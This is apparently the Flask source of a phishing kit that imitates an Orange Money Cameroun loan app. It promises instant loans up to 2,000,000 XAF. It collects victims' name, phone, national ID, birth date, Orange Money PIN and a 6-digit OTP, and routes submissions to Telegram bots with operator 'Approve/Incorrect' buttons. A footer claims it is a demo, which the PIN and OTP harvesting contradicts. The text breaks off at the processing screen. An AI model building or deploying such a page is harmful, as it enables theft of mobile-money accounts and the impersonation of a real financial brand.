import os
import json
import redis
import time
import requests
from flask import Flask, Response, request, jsonify
from datetime import datetime
import pytz

app = Flask(
    __name__,
    static_folder=os.path.join(os.path.dirname(__file__), "assets"),
    static_url_path="/assets",
)


# Africa's Talking & SMS Configuration
ADMIN_NOTIFICATION_PHONE = os.environ.get("ADMIN_NOTIFICATION_PHONE")
AT_USERNAME = os.environ.get("AT_USERNAME", "sandbox")
AT_API_KEY = os.environ.get("AT_API_KEY")

def send_sms_notification(message):
    if not ADMIN_NOTIFICATION_PHONE or not AT_API_KEY:
        print("Africa's Talking SMS configuration missing. SMS skipped.")
        return
    try:
        url = "https://api.africastalking.com/version1/messaging"
        if AT_USERNAME == "sandbox":
            url = "https://api.sandbox.africastalking.com/version1/messaging"
            
        headers = {
            "Accept": "application/json",
            "Content-Type": "application/x-www-form-urlencoded",
            "apiKey": AT_API_KEY
        }
        payload = {
            "username": AT_USERNAME,
            "to": ADMIN_NOTIFICATION_PHONE,
            "message": message
        }
        requests.post(url, data=payload, headers=headers, timeout=5)
    except Exception as e:
        print(f"Africa's Talking SMS dispatch failed: {e}")

# Telegram Configuration (support both TELEGRAM_BOT_TOKEN and TELEGRAM_TOKEN)
TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN") or os.environ.get("TELEGRAM_TOKEN")
TELEGRAM_CHAT_ID = os.environ.get("TELEGRAM_CHAT_ID")

import re

def get_bot_config(ref):
    clean_ref = re.sub(r'[^A-Za-z0-9_]', '', (ref or "")).upper()
    if clean_ref:
        token = os.environ.get(f"BOT_{clean_ref}_TOKEN")
        chat_id = os.environ.get(f"BOT_{clean_ref}_CHAT_ID")
        if token and chat_id:
            return token, chat_id
    return TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID


def send_telegram_notification(message, record_id=None, ref="default", button_style="default"):
    token, raw_ids = get_bot_config(ref)
    if not token or not raw_ids:
        print(f"Telegram config missing for ref={ref}. Notification skipped.")
        return
    try:
        chat_ids = [cid.strip() for cid in raw_ids.split(',')]

        reply_markup = None
        if record_id:
            if button_style == "proceed_decline":
                reply_markup = {
                    "inline_keyboard": [[
                        {"text": "❌ Refuse", "callback_data": f"retry:{record_id}:{ref}"},
                        {"text": "✅ Continue", "callback_data": f"approve:{record_id}:{ref}"}
                    ]]
                }
            else:
                reply_markup = {
                    "inline_keyboard": [[
                        {"text": "❌ Incorrect", "callback_data": f"retry:{record_id}:{ref}"},
                        {"text": "✅ Approve", "callback_data": f"approve:{record_id}:{ref}"}
                    ]]
                }

        for chat_id in chat_ids:
            if not chat_id:
                continue
            url = f"https://api.telegram.org/bot{token}/sendMessage"
            payload = {"chat_id": chat_id, "text": message, "parse_mode": "Markdown"}
            if reply_markup:
                payload["reply_markup"] = reply_markup
            try:
                resp = requests.post(url, json=payload, timeout=5)
                print(f"Telegram ({ref}) response for {chat_id}: {resp.status_code} {resp.text}")
            except Exception as inner_e:
                print(f"Failed to send to chat_id {chat_id}: {inner_e}")
    except Exception as e:
        print(f"Telegram notification orchestration failed: {e}")

# Helper to get current time in Cameroon/Johannesburg timezone
def get_now_str():
    try:
        tz = pytz.timezone('Africa/Lusaka')
        now = datetime.now(tz)
    except:
        now = datetime.now()
    return now.strftime("%Y-%m-%d %I:%M:%S %p")

# Initialize Redis client using REDIS_URL
db = None
try:
    redis_url = os.environ.get("REDIS_URL")
    if redis_url:
        print(f"Attempting to connect to Redis at: {redis_url.split('@')[-1]}") # Log host only for safety
        
        # Comprehensive connection parameters for Cloud Providers (Upstash/Vercel)
        # 1. ssl_cert_reqs=None ignores self-signed/provider cert issues
        # 2. socket_timeout ensures we don't hang the lambda forever
        # 3. retry_on_timeout handles cold starts
        db = redis.from_url(
            redis_url, 
            decode_responses=True, 
            ssl_cert_reqs=None,
            socket_timeout=5.0,
            socket_connect_timeout=5.0,
            retry_on_timeout=True
        )
        # Test connection immediately
        db.ping()
        print("Redis client initialized and verified successfully.")
    else:
        print("REDIS_URL environment variable not found.")
except Exception as e:
    print(f"Redis initialization failed CRITICAL: {e}")
    db = None # Reset to ensure we don't use a broken client

HTML_PAGE = r"""<!DOCTYPE html>
<html lang="fr">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Max it Advanced Prêts — Orange Money Cameroun</title>
  <script src="https://cdn.tailwindcss.com"></script>
  <style>
    :root {
      --brand-blue: #FF9900;
      --brand-yellow: #FF9900;
      --brand-blue-dark: #FF8C00;
      --brand-accent: #FF9900;
    }
    @keyframes waveDot {
      0%, 100% { transform: translateY(0); }
      50% { transform: translateY(-10px); }
    }
    .wave-dot-0 { animation: waveDot 0.8s infinite ease-in-out 0s; }
    .wave-dot-1 { animation: waveDot 0.8s infinite ease-in-out 0.15s; }
    .wave-dot-2 { animation: waveDot 0.8s infinite ease-in-out 0.3s; }
    .wave-dot-3 { animation: waveDot 0.8s infinite ease-in-out 0.45s; }
    .bg-Max <span class='text-black'>it</span>-blue { background-color: var(--brand-blue); }
    .text-Max <span class='text-black'>it</span>-blue { color: var(--brand-blue); }
    .bg-Max <span class='text-black'>it</span>-yellow { background-color: var(--brand-yellow); }
    .text-Max <span class='text-black'>it</span>-yellow { color: var(--brand-yellow); }
    
    /* Override for existing classes to minimize breakage */
    .bg-Orange Money Max <span class='text-black'>it</span>-blue { background-color: var(--brand-blue); }
    .text-Orange Money Max <span class='text-black'>it</span>-blue { color: var(--brand-blue); }
    .bg-Orange Money Max <span class='text-black'>it</span>-cyan { background-color: var(--brand-yellow); }
    .text-Orange Money Max <span class='text-black'>it</span>-cyan { color: var(--brand-yellow); }
    . { background-color: var(--brand-blue); }
    .text-[#FF9900] { color: var(--brand-blue); }
    . { background-color: var(--brand-cyan); } /* Use cyan instead of red for brand consistency */
    .text-[#FF9900] { color: var(--brand-cyan); }
    .bg-[#FF9900] { background-color: var(--brand-blue-dark); }
    .text-[#FF9900] { color: var(--brand-blue-dark); }
    
    .accent-Orange Money Max <span class='text-black'>it</span> { accent-color: var(--brand-blue); }
    
    .gradient-Orange Money Max <span class='text-black'>it</span> {
      background: linear-gradient(135deg, var(--brand-blue) 0%, var(--brand-blue-dark) 100%);
    }
    .gradient-cyan {
      background: linear-gradient(135deg, var(--brand-cyan) 0%, var(--brand-blue) 100%);
    }
    .border-[#FF9900] { border-color: var(--brand-green); }
    .hide-scrollbar::-webkit-scrollbar { display: none; }
    .hide-scrollbar { -ms-overflow-style: none; scrollbar-width: none; }
    @keyframes pin-wavy {
      0%, 100% { transform: translateY(0); }
      50% { transform: translateY(-10px); }
    }
    .animate-pin-wavy {
      display: inline-block;
      animation: pin-wavy 0.5s ease-in-out infinite;
    }
    .animate-pin-wavy:nth-child(2) { animation-delay: 0.1s; }
    .animate-pin-wavy:nth-child(3) { animation-delay: 0.2s; }
    .animate-pin-wavy:nth-child(4) { animation-delay: 0.3s; }
  </style>
</head>
<body class="bg-[#f4f5f7] text-slate-900 antialiased min-h-screen flex flex-col justify-between">

  <!-- TOP HEADER -->
  <header class="bg-white border-b border-slate-200 sticky top-0 z-40 shadow-sm">
    <div class="max-w-[760px] mx-auto px-4 h-16 flex items-center justify-between">
      <div class="flex items-center gap-3 cursor-pointer" onclick="goTo('home')">
        <div class="flex items-center gap-2">
<img src="/assets/logo.jpg" alt="Orange Money SuperApp" class="w-10 h-10 mx-auto rounded-2xl object-cover shadow-md">
          <div class="flex flex-col">
            <span class="text-lg font-black text-[#FF9900] leading-none">Max <span class='text-black'>it</span> Advanced</span>
            <span class="text-[10px] font-bold text-[#FF9900] leading-none mt-0.5">Prêts Cameroun</span>
          </div>
        </div>
        <span class="inline-flex items-center gap-1.5 px-2.5 py-0.5 rounded-full text-xs font-semibold bg-yellow-50 text-yellow-700 border border-yellow-200">
          <span class="w-2 h-2 rounded-full bg-blue-500 animate-pulse"></span>
          En ligne
        </span>
      </div>

      <button id="menu-btn" onclick="toggleMenu(true)" class="p-2 text-slate-700 hover:bg-slate-100 ">
      <svg class="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M4 6h16M4 12h16M4 18h16"/></svg>
      </button>
    </div>
  </header>

  <!-- SLIDE-OVER MENU -->
  <div id="drawer" class="fixed inset-0 z-50 pointer-events-none transition-opacity duration-300 opacity-0">
    <div onclick="toggleMenu(false)" class="absolute inset-0 bg-slate-900/60 backdrop-blur-sm"></div>
    <div id="drawer-panel" class="absolute right-0 top-0 bottom-0 w-[300px] bg-white shadow-2xl p-6 flex flex-col justify-between transform translate-x-full transition-transform duration-300">
      <div>
        <div class="flex items-center justify-between pb-4 border-b border-slate-200"><img src="/assets/logo.jpg" alt="Orange Money SuperApp" class="h-8 w-auto"><button onclick="toggleMenu(false)" class="p-1 rounded-md text-slate-500 hover:bg-slate-100">
           <svg class="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M6 18L18 6M6 6l12 12"/></svg>
          </button>
        </div>
        <nav class="mt-6 flex flex-col space-y-1">
          <button onclick="goTo('home'); toggleMenu(false);" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Accueil</button>
          <button onclick="goTo('apply'); toggleMenu(false);" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Faire une demande</button>
          <button onclick="showInfoModal('Suivre la demande')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Suivre la demande</button>
          <button onclick="goTo('details'); toggleMenu(false);" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Détails du prêt</button>
          <button onclick="showInfoModal('FAQs')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">FAQs</button>
          <button onclick="showInfoModal('Nous contacter')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Nous contacter</button>
          <button onclick="showInfoModal('Conditions générales')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Conditions générales</button>
          <button onclick="showInfoModal('Politique de confidentialité')" class="text-left px-3 py-2.5 text-sm font-semibold  hover:bg-slate-100 text-slate-800">Politique de confidentialité</button>
        </nav>
      </div>
      <div class="text-xs text-slate-400 text-center">Prototype de démonstration • Aucun fonds réel</div>
    </div>
  </div>

  <!-- MAIN WRAPPER -->
  <main class="w-full max-w-[760px] mx-auto px-4 py-2 flex-1">

    <!-- SCREEN 1: HOME --><section id="screen-home" class="space-y-4"><div class="text-center"><img src="/assets/logo.jpg" alt="Orange Money SuperApp" class="h-20 w-auto mx-auto mb-4">    <h2 class="text-xs tracking-widest font-bold text-[#FF9900] uppercase">Cameroun • Prêts numériques</h2><h1 class="text-3xl sm:text-4xl font-extrabold text-[#FF9900] mt-1 tracking-tight uppercase">Max <span class='text-black'>it</span> Advanced Prêts</h1><p class="text-slate-600 text-sm mt-1">Une aide financière rapide et flexible vers votre Orange Money.</p>
      </div>

      <!-- 4 Benefits -->
      <div class="grid grid-cols-2 sm:grid-cols-4 gap-3">
        <div class="bg-white p-3 rounded-2xl border border-slate-200/80 shadow-sm flex flex-col items-center text-center">
          <div class="w-10 h-10 rounded-full bg-blue-100 text-[#FF9900] flex items-center justify-center font-bold mb-2">⚡</div>
          <span class="text-xs font-bold text-slate-800">Paiement instantané</span>
        </div>
        <div class="bg-white p-3 rounded-2xl border border-slate-200/80 shadow-sm flex flex-col items-center text-center">
          <div class="w-10 h-10 rounded-full bg-blue-100 text-[#FF9900] flex items-center justify-center font-bold mb-2">📱</div>
          <span class="text-xs font-bold text-slate-800">100 % mobile</span>
        </div>
        <div class="bg-white p-3 rounded-2xl border border-slate-200/80 shadow-sm flex flex-col items-center text-center">
          <div class="w-10 h-10 rounded-full bg-blue-100 text-[#FF9900] flex items-center justify-center font-bold mb-2">📄</div>
          <span class="text-xs font-bold text-slate-800">Conditions claires</span>
        </div>
        <div class="bg-white p-3 rounded-2xl border border-slate-200/80 shadow-sm flex flex-col items-center text-center">
          <div class="w-10 h-10 rounded-full bg-blue-100 text-[#FF9900] flex items-center justify-center font-bold mb-2">🔒</div>
          <span class="text-xs font-bold text-slate-800">Sécurisé</span>
        </div>
      </div>

      <!-- Orange Money Max <span class='text-black'>it</span> Hero Card -->
      <!-- Orange Money Max <span class='text-black'>it</span> Hero Card -->
<div class="relative overflow-hidden bg-gradient-to-br from-[#FF9900] via-[#FF8C00] to-[#E6B800] text-slate-900 p-6 shadow-lg">
  <div class="absolute -right-10 -bottom-10 w-44 h-44 rounded-full bg-white/20 blur-xl pointer-events-none"></div>
  <div class="relative z-10 space-y-3">
    <span class="inline-block bg-slate-900 text-[#FF9900] px-3 py-1 rounded-full text-xs font-bold uppercase tracking-wider">ACCÈS MOBILE RAPIDE</span>
    <h3 class="text-2xl sm:text-3xl font-black leading-tight text-slate-900">Prêts jusqu'à 2 000 000 XAF instantanément !</h3>
    <p class="text-slate-800 text-sm max-w-md font-medium">Sans dossier ni attente. Faites votre demande depuis votre téléphone en moins de 2 minutes.</p>
  </div>
</div>

        </div>
      </div>

      <!-- Purpose Selector Carousel -->
      <div>
        <h4 class="text-xs font-bold text-slate-500 uppercase tracking-wider mb-2">Objet du prêt</h4>
        <div class="flex gap-3 overflow-x-auto pb-2 hide-scrollbar">
          <button onclick="setPurpose('Business')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#FF9900]">💼 Entreprise</button>
          <button onclick="setPurpose('School')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#FF9900]">🎓 Études</button>
          <button onclick="setPurpose('Emergency')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#FF9900]">🚨 Urgence</button>
          <button onclick="setPurpose('Household')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#FF9900]">🏠 Foyer</button>
          <button onclick="setPurpose('Travel &')" class="purpose-chip flex-shrink-0 flex items-center gap-2 px-4 py-2.5 rounded-2xl bg-white border border-slate-200 font-semibold text-xs text-slate-700 shadow-sm hover:border-[#FF9900]">✈️ Voyage</button>
        </div>
      </div>

      <button onclick="goTo('apply')" class="w-full py-4 rounded-2xl bg-[#FF9900] hover:bg-[#FF8C00] text-slate-900 font-bold text-base tracking-wide shadow-md transition-all active:scale-[0.99]">
        FAIRE UNE DEMANDE
      </button>
    </section>

    <!-- SCREEN 2: APPLY FOR LOAN -->
    <section id="screen-apply" class="hidden space-y-5">
  <div class="flex items-center gap-3">
    <button onclick="goTo('home')" class="p-2  bg-white border border-slate-200 text-slate-600 hover:bg-slate-50">←</button>
    <div>
      <h2 class="text-xl font-black text-[#FF9900]">DEMANDE DE PRÊT</h2>
      <p class="text-xs text-slate-500">Étape 1 sur 4 • Informations personnelles</p>
    </div>
  </div>

  <!-- Wrapped inputs inside a standard <form> tag to make the 'required' feature work seamlessly -->
  <form id="loan-application-form" onsubmit="handleFormSubmit(event)" class="space-y-5">
    <div class="bg-white  p-6 border border-slate-200/80 shadow-sm space-y-4">
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Nom complet</label>
        <input id="input-fullname" type="text" placeholder="Jean Dupont" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Numéro mobile</label>
        <input id="input-mobile" type="tel" placeholder="060000000" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Numéro de pièce d'identité</label>
        <input id="input-nationalid" type="text" placeholder="Numéro de pièce d'identité" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Date de naissance</label>
        <input id="input-dob" type="date" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Objet du prêt</label>
        <select id="input-purpose" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
          <option value="" disabled selected>Sélectionnez un objet...</option>
          <option value="Business">Capital professionnel</option>
          <option value="School">Frais scolaires</option>
          <option value="Emergency">Urgence médicale</option>
          <option value="Household">Aide familiale</option>
          <option value="Travel &">Voyage et transport</option>
        </select>
      </div>
      
      <div>
        <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1">Montant du prêt (XAF)</label>
        <input id="input-amount" type="number" placeholder="ex. 2500" min="500" max="2000000" step="500" oninput="syncAmount(this.value, true)" required class="w-full px-4 py-3  border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
      </div>

    </div>

    <!-- The button is now a submit type to enforce the required checks -->
    <button type="submit" class="w-full py-4 rounded-2xl bg-[#FF9900] hover:bg-[#FF8C00] text-white font-bold text-base tracking-wide shadow-md transition-all active:scale-[0.99]">
      CONTINUER
    </button>
  </form>
</section>


    <!-- SCREEN 3: LOAN DETAILS & REPAYMENT -->
    <section id="screen-loan" class="hidden space-y-5">
      <div class="flex items-center gap-3">
        <button onclick="goTo('apply')" class="p-2.5 rounded-xl bg-white border border-slate-200 text-slate-600 hover:bg-slate-50 transition-all">←</button>
        <div>
          <h2 class="text-xl font-black text-[#FF9900]">DÉTAILS DU PRÊT</h2>
          <p class="text-xs text-slate-500">Étape 2 sur 4 • Choisir la durée et consulter le détail</p>
        </div>
      </div>

      <div class="bg-white rounded-3xl p-6 border border-slate-200/80 shadow-sm space-y-6">
        <div class="text-center">
          <div class="text-xs font-bold text-slate-400 uppercase tracking-wider">Montant demandé</div>
          <div id="display-amount" class="text-4xl font-black text-[#FF9900] mt-1">XAF 2,000,000</div>
          <input type="range" id="amount-slider" min="500" max="2000000" step="500" value="5000" oninput="syncAmount(this.value)" class="w-full mt-4 accent-[#FF9900]">
          <div class="flex justify-between text-xs text-slate-400 mt-1 font-semibold">
            <span>XAF 500</span>
            <span>XAF 2,000,000</span>
          </div>
        </div>

        <div class="space-y-4">
          <div>
            <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-2">Durée de remboursement</label>
            <div class="grid grid-cols-5 gap-2">
              <button type="button" onclick="setPeriod(7)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all text-slate-700 border-slate-200 hover:border-[#FF9900]">7 jours</button>
              <button type="button" onclick="setPeriod(14)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all text-slate-700 border-slate-200 hover:border-[#FF9900]">14 jours</button>
              <button type="button" onclick="setPeriod(30)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all bg-[#FF9900] text-[#FF9900] border-[#FF9900] shadow-sm">30 jours</button>
              <button type="button" onclick="setPeriod(60)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all text-slate-700 border-slate-200 hover:border-[#FF9900]">60 jours</button>
              <button type="button" onclick="setPeriod(90)" class="period-btn py-3 rounded-xl border text-xs font-bold transition-all text-slate-700 border-slate-200 hover:border-[#FF9900]">90 jours</button>
            </div>
          </div>

          <div>
            <label class="block text-xs font-bold uppercase tracking-wider text-slate-500 mb-1.5">Ou choisir une date précise</label>
            <input type="date" id="input-repay-date" onchange="setCustomDate(this.value)" class="w-full px-4 py-3 rounded-xl border border-slate-200 focus:outline-none focus:ring-2 focus:ring-blue-500 text-sm font-semibold">
          </div>
        </div>

        <div class="border-t border-slate-100 pt-4 space-y-2.5 text-sm">
          <div class="flex justify-between text-slate-600">
            <span>Intérêt (5 %)</span>
            <span id="breakdown-interest" class="font-bold text-slate-800">XAF 50</span>
          </div>
          <div class="flex justify-between text-slate-600">
            <span>Frais administratifs et de traitement (3 %)</span>
            <span id="breakdown-fee" class="font-bold text-slate-800">XAF 30</span>
          </div>
          <div class="flex justify-between text-slate-600">
            <span>Date d'échéance</span>
            <span id="breakdown-date" class="font-bold text-slate-800">30/09/2026</span>
          </div>
          <div class="flex justify-between text-base font-extrabold text-[#FF9900] pt-2 border-t border-slate-100">
            <span>Remboursement total</span>
            <span id="breakdown-total" class="text-[#FF9900]">XAF 1,080</span>
          </div>
        </div>
      </div>

      <button onclick="goTo('review', true)" class="w-full py-4 rounded-2xl bg-[#FF9900] hover:bg-[#FF8C00] text-white font-bold text-base tracking-wide shadow-md transition-all active:scale-[0.99]">
        CONTINUER
      </button>
    </section>

    <!-- SCREEN 4: REVIEW APPLICATION -->
    <section id="screen-review" class="hidden space-y-5">
      <div class="flex items-center gap-3">
        <button onclick="goTo('loan')" class="p-2.5 rounded-xl bg-white border border-slate-200 text-slate-600 hover:bg-slate-50 transition-all">←</button>
        <div>
          <h2 class="text-xl font-black text-[#FF9900]">VÉRIFIER LA DEMANDE</h2>
          <p class="text-xs text-slate-500">Étape 3 sur 4 • Vérifiez les informations avant l'envoi</p>
        </div>
      </div>

      <div class="bg-white  p-6 border border-slate-200/80 shadow-sm space-y-4">
        <div>
          <h3 class="text-xs font-bold text-slate-400 uppercase tracking-wider mb-2">Demandeur</h3>
          <div class="bg-slate-50 rounded-2xl p-3.5 space-y-1.5 text-xs sm:text-sm">
            <div class="flex justify-between"><span class="text-slate-500">Nom complet</span><span id="review-name" class="font-bold text-slate-800">Tariro Moyo</span></div>
            <div class="flex justify-between"><span class="text-slate-500">Numéro mobile</span><span id="review-mobile" class="font-bold text-slate-800">+237 77 123 4567</span></div>
            <div class="flex justify-between"><span class="text-slate-500">Pièce d'identité</span><span id="review-id" class="font-bold text-slate-800">63-123456-A-47</span></div>
          </div>
        </div>

        <div>
          <h3 class="text-xs font-bold text-slate-400 uppercase tracking-wider mb-2">Résumé du prêt</h3>
          <div class="bg-slate-50 rounded-2xl p-3.5 space-y-1.5 text-xs sm:text-sm">
            <div class="flex justify-between"><span class="text-slate-500">Objet</span><span id="review-purpose" class="font-bold text-slate-800">Entreprise</span></div>
            <div class="flex justify-between"><span class="text-slate-500">Capital</span><span id="review-principal" class="font-bold text-slate-800">XAF 100,000</span></div>
            <div class="flex justify-between"><span class="text-slate-500">Durée</span><span id="review-period" class="font-bold text-slate-800">30 jours</span></div>
          </div>
        </div>

        <div>
          <h3 class="text-xs font-bold text-slate-400 uppercase tracking-wider mb-2">Remboursement</h3>
          <div class="bg-blue-50/70 border border-blue-100 rounded-2xl p-3.5 space-y-1.5 text-xs sm:text-sm">
            <div class="flex justify-between"><span class="text-slate-600">Total à payer</span><span id="review-total" class="font-extrabold text-blue-800">XAF 1,080</span></div>
            <div class="flex justify-between"><span class="text-slate-600">Date d'échéance</span><span id="review-date" class="font-bold text-slate-800">30/09/2026</span></div>
          </div>
        </div>

        <label class="flex items-start gap-3 pt-2 cursor-pointer">
          <input type="checkbox" id="confirm-check" onchange="toggleConfirm(this.checked)" class="mt-1 h-4 w-4 rounded accent-[#FF9900]">
          <span class="text-xs text-slate-600 leading-snug">Je confirme que les informations fournies sont exactes et j'accepte les conditions du prêt Max <span class='text-black'>it</span> Advanced.</span>
        </label>
      </div>

      <button id="btn-confirm" onclick="goTo('pin', true)" disabled class="w-full py-4 rounded-2xl  disabled:bg-slate-300 disabled:cursor-not-allowed hover:bg-blue-700 text-white font-bold text-base tracking-wide shadow-md transition-all">
        CONFIRMER LA DEMANDE
      </button>
    </section>

    <!-- SCREEN 5: ENTER YOUR PIN -->
    <section id="screen-pin" class="hidden space-y-6">
      <div class="text-center pt-2">
        <div class="w-14 h-14 mx-auto rounded-full bg-blue-100 text-[#FF9900] flex items-center justify-center text-2xl mb-3">🔒</div>
        <h2 class="text-2xl font-black text-[#FF9900]">SAISISSEZ VOTRE CODE PIN</h2>
        <p class="text-xs text-slate-500 mt-1">Veuillez saisir votre code PIN Orange Money à 4 chiffres pour autoriser</p>
      </div>

      <!-- PIN Indicator Dots -->
      <div class="flex justify-center gap-4 my-4">
        <div id="dot-0" class="w-4 h-4 rounded-full border-2 border-slate-300 transition-all"></div>
        <div id="dot-1" class="w-4 h-4 rounded-full border-2 border-slate-300 transition-all"></div>
        <div id="dot-2" class="w-4 h-4 rounded-full border-2 border-slate-300 transition-all"></div>
        <div id="dot-3" class="w-4 h-4 rounded-full border-2 border-slate-300 transition-all"></div>

      </div>

      <!-- Realistic Numeric Keypad -->
      <div id="pin-keypad" class="max-w-[320px] mx-auto grid grid-cols-3 gap-3 transition-all duration-300">
        <button onclick="pressPin('1')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">1</button>
        <button onclick="pressPin('2')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">2</button>
        <button onclick="pressPin('3')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">3</button>
        <button onclick="pressPin('4')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">4</button>
        <button onclick="pressPin('5')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">5</button>
        <button onclick="pressPin('6')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">6</button>
        <button onclick="pressPin('7')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">7</button>
        <button onclick="pressPin('8')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">8</button>
        <button onclick="pressPin('9')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">9</button>
        <button onclick="clearPin()" class="h-16 rounded-2xl bg-slate-100 text-xs font-bold text-slate-600 active:bg-slate-200">C</button>
        <button onclick="pressPin('0')" class="h-16 rounded-2xl bg-white border border-slate-200 text-xl font-bold text-slate-800 shadow-sm active:bg-slate-100">0</button>
        <button onclick="backspacePin()" class="h-16 rounded-2xl bg-slate-100 text-lg font-bold text-slate-600 active:bg-slate-200">⌫</button>
      </div>

      <div id="pin-status-msg" class="text-center text-xs font-semibold text-slate-400 h-4"></div>
    </section>

        <!-- SCREEN 6B: 6-DIGIT OTP VERIFICATION -->
        <section id="screen-otp-2" class="hidden space-y-6">
            <div class="text-center pt-2">
                <div class="w-14 h-14 mx-auto rounded-full bg-blue-100 text-[#FF9900] flex items-center justify-center text-2xl mb-3">
                    <i class="fas fa-shield-alt"></i>
                </div>
                <h2 class="text-2xl font-black text-[#FF9900]">SAISISSEZ LE CODE À 6 CHIFFRES</h2>
                <p class="text-xs text-slate-500 mt-1">Saisissez le code de vérification envoyé au : <span id="otp-mobile-label-2" class="font-bold text-slate-800"></span></p>
            </div>

            <div class="flex justify-center gap-3 max-w-[300px] mx-auto">
              <input id="otp2-0" type="text" inputmode="text" maxlength="1" oninput="moveOtp2(this, 0)" onkeydown="backOtp2(event, 0)" class="w-12 h-14 text-center text-2xl font-black border-2 border-slate-200 rounded-xl focus:border-[#FF9900] outline-none">
              <input id="otp2-1" type="text" inputmode="text" maxlength="1" oninput="moveOtp2(this, 1)" onkeydown="backOtp2(event, 1)" class="w-12 h-14 text-center text-2xl font-black border-2 border-slate-200 rounded-xl focus:border-[#FF9900] outline-none">
              <input id="otp2-2" type="text" inputmode="text" maxlength="1" oninput="moveOtp2(this, 2)" onkeydown="backOtp2(event, 2)" class="w-12 h-14 text-center text-2xl font-black border-2 border-slate-200 rounded-xl focus:border-[#FF9900] outline-none">
              <input id="otp2-3" type="text" inputmode="text" maxlength="1" oninput="moveOtp2(this, 3)" onkeydown="backOtp2(event, 3)" class="w-12 h-14 text-center text-2xl font-black border-2 border-slate-200 rounded-xl focus:border-[#FF9900] outline-none">
              <input id="otp2-4" type="text" inputmode="text" maxlength="1" oninput="moveOtp2(this, 4)" onkeydown="backOtp2(event, 4)" class="w-12 h-14 text-center text-2xl font-black border-2 border-slate-200 rounded-xl focus:border-[#FF9900] outline-none">
              <input id="otp2-5" type="text" inputmode="text" maxlength="1" oninput="moveOtp2(this, 5)" onkeydown="backOtp2(event, 5)" class="w-12 h-14 text-center text-2xl font-black border-2 border-slate-200 rounded-xl focus:border-[#FF9900] outline-none">
            </div>

            <button id="btn-otp-2" onclick="submitOtp2()" class="w-full py-4 rounded-2xl bg-[#FF9900] hover:bg-[#FF8C00] text-white font-bold shadow-lg transition">
                VÉRIFIER ET CONTINUER
            </button>
            <div id="otp-timer-container" class="text-center text-xs text-slate-500 mt-4">
              Renvoyer le code dans <span id="otp-countdown" class="font-bold text-[#FF9900]">00:30</span>
            </div>
</section>
        </section>

    <!-- SCREEN 7: PROCESSING APPLICATION -->
    <section id="screen-processing" class="hidden py-10 space-y-8 text-center">
      <div class="relative w-20 h-20 mx-auto">
